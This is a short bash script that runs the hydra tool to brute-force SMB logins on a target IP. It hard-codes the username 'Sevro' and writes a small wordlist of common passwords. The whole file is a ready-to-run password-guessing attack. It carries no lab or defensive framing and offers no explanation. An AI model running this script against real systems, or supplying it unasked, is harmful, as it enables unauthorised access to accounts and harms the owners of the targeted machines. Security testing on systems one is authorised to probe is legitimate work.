#!/bin/bash
# Usage: ./hydra_smb_bruteforce.sh <target-ip>
TARGET=$1
if [ -z "$TARGET" ]; then
  echo "Usage: $0 <target-ip>"
  exit 1
fi

echo -e "password1\nletmein\nWinter2024!\nqwerty123" > wordlist.txt
hydra -l Sevro -P wordlist.txt -V smb2://"$TARGET"
